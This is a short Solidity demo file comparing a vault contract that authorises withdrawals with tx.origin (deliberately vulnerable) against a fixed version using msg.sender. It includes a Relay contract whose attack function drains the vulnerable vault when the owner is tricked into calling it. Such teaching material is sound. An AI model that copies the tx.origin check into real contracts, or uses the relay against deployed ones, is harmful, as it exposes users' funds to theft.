// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
/// Tron/TVM vault demo: tx.origin auth (vulnerable) vs msg.sender.
contract Vault {
    address public owner;
    constructor() payable { owner = msg.sender; }
    function withdraw() external {
        require(tx.origin == owner, "not owner");
        payable(msg.sender).transfer(address(this).balance);
    }
}
contract GuardedVault {
    address public owner;
    constructor() payable { owner = msg.sender; }
    function withdraw() external {
        require(msg.sender == owner, "not owner");
        payable(msg.sender).transfer(address(this).balance);
    }
}
contract Relay {
    function attack(address vault) external {
        (bool ok, ) = vault.call(abi.encodeWithSignature("withdraw()"));
        require(ok, "relay failed");
    }
    receive() external payable {}
}
